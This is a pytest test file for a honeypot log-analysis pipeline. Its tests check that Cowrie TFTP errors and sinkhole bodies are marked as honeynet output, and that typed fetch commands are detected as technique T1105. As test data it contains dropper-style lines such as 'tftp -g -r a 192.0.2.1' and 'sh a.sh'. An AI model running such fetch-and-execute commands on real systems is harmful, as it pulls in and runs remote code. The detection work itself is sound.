import pytest

DT = "2027-01-02"
SESSION = "a1b2c3d4e5f6"
NAME_FAILURE = "tftp: files.example.com: Name or service not known\n"
TFTP_ERRORS = ["tftp: TFTP: Transfer timed out\n", "tftp: Transfer timed out\n", NAME_FAILURE]


@pytest.fixture
def open_session(open_views):
    def open_database(*inputs, event_id="cowrie.command.input"):
        records = [
            {
                "timestamp": f"{DT}T12:00:{second:02}.000000Z",
                "eventid": event_id,
                "session": SESSION,
                "src_ip": "203.0.113.7",
                "input": text,
            }
            for second, text in enumerate(inputs)
        ]
        return open_views(
            {
                # DuckDB cannot create a view on a source that has no object.
                ("suricata", "sensor", DT): [{"event_type": "made-up"}],
                ("cowrie", "honeypot-1", DT): records,
                ("opencanary", "honeypot-1", DT): [{"logtype": 1}],
            }
        )

    return open_database


def marks(views):
    return views.execute(
        "SELECT input, honeynet_produced FROM cowrie_events ORDER BY event_time"
    ).fetchall()


def session_counts(views):
    return views.execute(
        "SELECT input_events, fetch_commands FROM honeypot_sessions WHERE source = 'cowrie'"
    ).fetchall()


def techniques(views):
    return views.execute(
        "SELECT technique_id, evidence, matched_events FROM session_techniques"
    ).fetchall()


def test_sinkhole_body_is_marked_and_not_counted(open_session, sinkhole_body):
    views = open_session("sh a.sh", sinkhole_body)
    assert marks(views) == [("sh a.sh", False), (sinkhole_body, True)]
    assert session_counts(views) == [(1, 0)]


@pytest.mark.parametrize("text", [*TFTP_ERRORS, *(error.rstrip("\n") for error in TFTP_ERRORS)])
def test_cowrie_tftp_error_is_marked_and_not_counted(open_session, text):
    views = open_session("sh a.sh", text)
    assert marks(views) == [("sh a.sh", False), (text, True)]
    assert session_counts(views) == [(1, 0)]


@pytest.mark.parametrize(
    "text",
    [
        "uname -a",
        "tftp -g -r a 192.0.2.1",
        "echo tftp: Transfer timed out",
        "tftp: Transfer timed out; uname -a",
        "tftp: Transfer timed out\nuname -a\n",
        "tftp: a b: Name or service not known",
        "",
    ],
)
def test_typed_command_is_not_marked(open_session, text):
    views = open_session(text)
    assert marks(views) == [(text, False)]
    assert session_counts(views)[0][0] == 1


def test_sinkhole_body_with_other_text_is_not_marked(open_session, sinkhole_body):
    views = open_session(sinkhole_body + "uname -a\n")
    assert marks(views) == [(sinkhole_body + "uname -a\n", False)]


def test_only_command_input_is_marked(open_session, sinkhole_body):
    views = open_session(sinkhole_body, None, event_id="cowrie.command.failed")
    assert marks(views) == [(sinkhole_body, False), (None, False)]


def test_marked_input_gives_no_technique(open_session):
    assert techniques(open_session(NAME_FAILURE)) == []


def test_marked_input_does_not_hide_technique_of_typed_command(open_session):
    views = open_session("tftp -g -r a files.example.com", NAME_FAILURE)
    assert techniques(views) == [("T1105", "pattern", 1)]
    assert session_counts(views) == [(1, 1)]
